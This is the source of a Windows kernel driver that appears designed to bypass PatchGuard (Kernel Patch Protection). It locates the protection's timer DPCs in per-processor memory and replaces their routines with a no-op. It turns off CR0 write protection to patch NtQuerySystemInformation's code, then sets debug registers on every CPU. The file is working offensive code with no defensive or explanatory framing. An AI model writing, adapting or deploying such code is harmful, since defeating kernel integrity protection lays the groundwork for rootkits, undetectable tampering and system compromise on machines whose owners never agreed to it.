#include <ntifs.h>
#include <ntddk.h>
#include <intrin.h>
#define DbgPrint(fmt, ...) DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL, fmt, ##__VA_ARGS__)
typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, *PRTL_PROCESS_MODULE_INFORMATION;
typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, *PRTL_PROCESS_MODULES;
extern "C" 
NTSTATUS NTAPI ZwQuerySystemInformation(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);
#define MAX_MODULES 512
typedef struct _MODULE_BOUNDS {
    ULONG64 Base;
    ULONG64 End;
} MODULE_BOUNDS;
MODULE_BOUNDS g_Modules[MAX_MODULES];
ULONG g_ModuleCount = 0;
BOOLEAN init_mods() {
    ULONG bytes = 0;
    ZwQuerySystemInformation(11, NULL, 0, &bytes); 
    if (bytes == 0) return FALSE;
    PRTL_PROCESS_MODULES mods = (PRTL_PROCESS_MODULES)ExAllocatePoolWithTag(NonPagedPool, bytes, 'sdoM');
    if (!mods) return FALSE;
    if (NT_SUCCESS(ZwQuerySystemInformation(11, mods, bytes, &bytes))) {
        g_ModuleCount = 0;
        for (ULONG i = 0; i < mods->NumberOfModules && i < MAX_MODULES; i++) {
            g_Modules[i].Base = (ULONG64)mods->Modules[i].ImageBase;
            g_Modules[i].End = g_Modules[i].Base + mods->Modules[i].ImageSize;
            g_ModuleCount++;
        }
    }
    ExFreePoolWithTag(mods, 'sdoM');
    return TRUE;
}
BOOLEAN in_mod(ULONG64 Address) {
    for (ULONG i = 0; i < g_ModuleCount; i++) {
        if (Address >= g_Modules[i].Base && Address <= g_Modules[i].End) {
            return TRUE; 
        }
    }
    return FALSE; 
}
void dummy_dpc(PKDPC Dpc, PVOID DeferredContext, PVOID SystemArgument1, PVOID SystemArgument2) {
    UNREFERENCED_PARAMETER(Dpc);
    UNREFERENCED_PARAMETER(DeferredContext);
    UNREFERENCED_PARAMETER(SystemArgument1);
    UNREFERENCED_PARAMETER(SystemArgument2);
}
void nuke_pg() {
    ULONG64 prcb = __readgsqword(0x20);
    for (ULONG offset = 0x1000; offset < 0x8000; offset += sizeof(PVOID)) {
        PKTIMER tmr = (PKTIMER)(prcb + offset);
        if (!MmIsAddressValid(tmr)) continue;
        __try {
            if (tmr->Header.Type == 8 || tmr->Header.Type == 9) {
                if (tmr->Header.Size == 0x28) {
                    PKDPC Dpc = tmr->Dpc;
                    if (Dpc && MmIsAddressValid(Dpc)) {
                        if (Dpc->Type == 19 && Dpc->Importance == 0x20) {
                            ULONG64 rtn = (ULONG64)Dpc->DeferredRoutine;
                            if (rtn && !in_mod(rtn)) {
                                DbgPrint("pg_tmr: %p (r: %p, type: %X)\n", tmr, rtn, Dpc->Type);
                                _InterlockedExchange64((volatile LONG64*)&Dpc->DeferredRoutine, (LONG64)dummy_dpc);
                                DbgPrint("disarmed cpu%u\n", KeGetCurrentProcessorNumber());
                            }
                        }
                    }
                }
            }
        } __except(EXCEPTION_EXECUTE_HANDLER) {
            continue;
        }
    }
}
void wp_off() {
    ULONG64 cr0 = __readcr0();
    cr0 &= ~(1ULL << 16);
    __writecr0(cr0);
}
void wp_on() {
    ULONG64 cr0 = __readcr0();
    cr0 |= (1ULL << 16);
    __writecr0(cr0);
}
void pg_tst() {
    UNICODE_STRING rtnName;
    RtlInitUnicodeString(&rtnName, L"NtQuerySystemInformation");
    PVOID rtnAddress = MmGetSystemRoutineAddress(&rtnName);
    if (rtnAddress) {
        DbgPrint("ntquery ptr: %p\n", rtnAddress);
        PUCHAR p = (PUCHAR)rtnAddress;
        for (ULONG i = 0; i < 0x2000; i++) {
            if (p[i] == 0xCC && p[i+1] == 0xCC && p[i+2] == 0xCC && p[i+3] == 0xCC) {
                DbgPrint("pad: %p\n", &p[i]);
                wp_off();
                p[i] = 0x90; 
                wp_on();
                DbgPrint("pad patched\n");
                DbgPrint("pg test wait...\n");
                return;
            }
        }
        DbgPrint("err: no pad\n");
    } else {
        DbgPrint("err: no ntquery\n");
    }
}
void inj_dr0() {
    DbgPrint("injecting dr0 cpu%u\n", KeGetCurrentProcessorNumber());
    ULONG64 dummy_addr = 0xFFFF800000000000;
    ULONG64 dr7 = __readdr(7);
    dr7 |= 0x101; 
    __writedr(0, dummy_addr);
    __writedr(7, dr7);
    DbgPrint("dr0 set (cpu%u, dr7:%llX)\n", KeGetCurrentProcessorNumber(), dr7);
}
extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = [](PDRIVER_OBJECT) {
        DbgPrint("unload\n");
    };
    DbgPrint("init\n");
    if (!init_mods()) {
        DbgPrint("err: module list\n");
        return STATUS_UNSUCCESSFUL;
    }
    KAFFINITY act_procs = KeQueryActiveProcessors();
    for (ULONG i = 0; i < sizeof(KAFFINITY) * 8; i++) {
        if (act_procs & (1ULL << i)) {
            KAFFINITY old_aff = KeSetSystemAffinityThreadEx((KAFFINITY)(1ULL << i));
            nuke_pg();
            KeRevertToUserAffinityThreadEx(old_aff);
        }
    }
    DbgPrint("phase1 ok\n");
    pg_tst();
    DbgPrint("phase2 start\n");
    for (ULONG i = 0; i < sizeof(KAFFINITY) * 8; i++) {
        if (act_procs & (1ULL << i)) {
            KAFFINITY old_aff = KeSetSystemAffinityThreadEx((KAFFINITY)(1ULL << i));
            inj_dr0();
            KeRevertToUserAffinityThreadEx(old_aff);
        }
    }
    return STATUS_SUCCESS;
}

